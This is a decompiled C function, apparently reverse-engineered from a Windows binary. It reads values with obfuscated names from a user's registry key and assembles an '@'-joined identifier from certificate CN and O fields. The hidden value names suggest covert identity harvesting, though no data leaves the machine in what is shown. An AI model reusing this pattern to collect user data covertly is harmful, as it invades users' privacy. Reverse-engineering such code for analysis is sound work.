WCHAR *__cdecl sub_10242000(LPCWSTR lpSubKey)
{
  BYTE *v1; // eax
  WCHAR *v2; // esi
  BYTE *v4; // eax
  WCHAR *v5; // ecx
  __int16 v6; // ax
  BYTE *v7; // eax
  DWORD v8; // ebx
  DWORD v9; // eax
  char v10; // dl
  DWORD v11; // edx
  int v12; // edi
  CHAR *v13; // ebx
  int v14; // eax
  int v15; // ecx
  char *v16; // esi
  CHAR v17; // dl
  CHAR *v18; // ecx
  int v19; // edx
  int v20; // eax
  int v21; // ebx
  CHAR *v22; // ecx
  CHAR v23; // al
  WCHAR *v24; // ecx
  __int16 v25; // ax
  _BYTE *v26; // eax
  int v27; // edi
  WCHAR *v28; // ecx
  int v29; // edx
  WCHAR v30; // ax
  WCHAR *v31; // ecx
  __int16 v32; // ax
  CHAR *v33; // [esp+Ch] [ebp-2Ch]
  WCHAR *v34; // [esp+10h] [ebp-28h]
  int v35; // [esp+18h] [ebp-20h]
  DWORD v36; // [esp+1Ch] [ebp-1Ch]
  DWORD v37; // [esp+20h] [ebp-18h]
  DWORD v38; // [esp+24h] [ebp-14h]
  HKEY phkResult; // [esp+28h] [ebp-10h] BYREF
  DWORD Type; // [esp+2Ch] [ebp-Ch] BYREF
  DWORD v41; // [esp+30h] [ebp-8h]
  DWORD cbData; // [esp+34h] [ebp-4h] BYREF

  cbData = 1024;
  Type = 1;
  if ( RegOpenKeyExW(HKEY_CURRENT_USER, lpSubKey, 0, 0xF003Fu, &phkResult) != 0 )
    return nullptr;
  if ( sub_10254290(phkResult, (int)"Hdzde", &Type, nullptr, &cbData) == 0 && cbData != 0 )
  {
    v1 = (BYTE *)malloc(2 * ((int)cbData / 2) + 2);
    v2 = (WCHAR *)v1;
    if ( v1 != nullptr )
    {
      *(_WORD *)&v1[2 * (cbData >> 1)] = 0;
      sub_10254290(phkResult, (int)"Hdzde", &Type, v1, &cbData);
      return v2;
    }
    return nullptr;
  }
  if ( sub_10254290(phkResult, (int)"Ljxb|uy)Uld~", &Type, nullptr, &cbData) != 0 )
    return nullptr;
  if ( cbData == 0 )
    return nullptr;
  v4 = (BYTE *)malloc(2 * ((int)cbData / 2) + 2);
  v2 = (WCHAR *)v4;
  if ( v4 == nullptr )
    return nullptr;
  *(_WORD *)&v4[2 * (cbData >> 1)] = 0;
  sub_10254290(phkResult, (int)"Ljxb|uy)Uld~", &Type, v4, &cbData);
  if ( (unsigned __int8)sub_10256F10(v2) != 0 )
    return v2;
  sub_10254290(phkResult, (int)&unk_102DAEB8, &Type, (LPBYTE)v2, &cbData);
  if ( cbData == 0 )
    return v2;
  v5 = v2;
  do
    v6 = *v5++;
  while ( v6 != 0 );
  memset(v2, 0, 2 * (v5 - (v2 + 1)));
  free(v2);
  v7 = (BYTE *)malloc(2 * ((int)cbData / 2) + 2);
  v2 = (WCHAR *)v7;
  v34 = (WCHAR *)v7;
  if ( v7 == nullptr )
    return nullptr;
  *(_WORD *)&v7[2 * (cbData >> 1)] = 0;
  sub_10254290(phkResult, (int)&unk_102DAEB8, &Type, v7, &cbData);
  v8 = 0;
  v37 = 0;
  v9 = 0;
  v41 = 0;
  v38 = 0;
  if ( cbData == 0 )
    return v2;
  do
  {
    if ( *((_BYTE *)v2 + v9) != 47 )
      goto LABEL_35;
    v10 = *((_BYTE *)v2 + v9 + 1);
    if ( v10 != 79 )
    {
      if ( v10 == 67 && *((_BYTE *)v2 + v9 + 2) == 78 )
      {
        v9 += 3;
        while ( *((_BYTE *)v2 + ++v9) != 47 )
        {
          if ( v9 >= cbData )
            goto LABEL_35;
        }
        if ( *((_BYTE *)v2 + v9 + 1) == 67 && *((_BYTE *)v2 + v9 + 2) == 78 && *((_BYTE *)v2 + v9 + 3) == 61 )
        {
          v9 += 4;
          v38 = v9;
          do
            ++v9;
          while ( *((_BYTE *)v2 + v9) != 47 && v9 < cbData );
          v8 = v9;
        }
      }
LABEL_35:
      v11 = v41;
      goto LABEL_36;
    }
    v9 += 3;
    v37 = v9;
    do
      ++v9;
    while ( *((_BYTE *)v2 + v9) != 47 && v9 < cbData );
    v11 = v9;
    v41 = v9;
LABEL_36:
    ++v9;
  }
  while ( v9 < cbData );
  v36 = v8;
  if ( v11 == 0 || v8 == 0 || v8 > cbData || v11 > cbData )
    return v2;
  v12 = 0;
  v35 = v8 - v38;
  v13 = (CHAR *)calloc(v11 + 1 + v8 - v38 - v37, 1u);
  v14 = v35;
  v15 = 0;
  v33 = v13;
  if ( v35 > 0 )
  {
    v16 = (char *)v2 + v38;
    do
    {
      v17 = v16[v15];
      if ( v17 == 32 )
      {
        ++v12;
      }
      else
      {
        v13[v15 - v12] = v17;
        v14 = v35;
      }
      ++v15;
    }
    while ( v15 < v14 );
    v2 = v34;
  }
  v18 = &v13[-v12];
  if ( (int)(v36 - v12 - v38 - 1) > 0 )
    v18[v36 - v38 - 1] = 64;
  v19 = 0;
  v20 = v41 - v37;
  v41 = v20;
  if ( v20 > 0 )
  {
    v21 = v20;
    v22 = &v18[v36 - v38];
    do
    {
      v23 = *((_BYTE *)v2 + v37 + v19);
      ++v22;
      ++v19;
      *(v22 - 1) = v23;
    }
    while ( v19 < v21 );
    v13 = v33;
  }
  v24 = v2;
  do
    v25 = *v24++;
  while ( v25 != 0 );
  memset(v2, 0, 2 * (v24 - (v2 + 1)));
  free(v2);
  v2 = sub_1023A870(v13);
  if ( v13 != nullptr )
  {
    memset(v13, 0, strlen(v13));
    free(v13);
  }
  if ( (unsigned __int8)sub_10256F10(v2) != 0 )
    return v2;
  v26 = calloc(wcslen(v2) + 5, 2u);
  v27 = (int)v26;
  if ( v26 != nullptr )
  {
    v28 = v2;
    v29 = v26 - (_BYTE *)v2;
    do
    {
      v30 = *v28++;
      *(WCHAR *)((char *)v28 + v29 - 2) = v30;
    }
    while ( v30 != 0 );
    sub_1023B370(v27, "#jt`");
  }
  if ( v2 != nullptr )
  {
    v31 = v2;
    do
      v32 = *v31++;
    while ( v32 != 0 );
    memset(v2, 0, 2 * (v31 - (v2 + 1)));
    free(v2);
  }
  return (WCHAR *)v27;
}
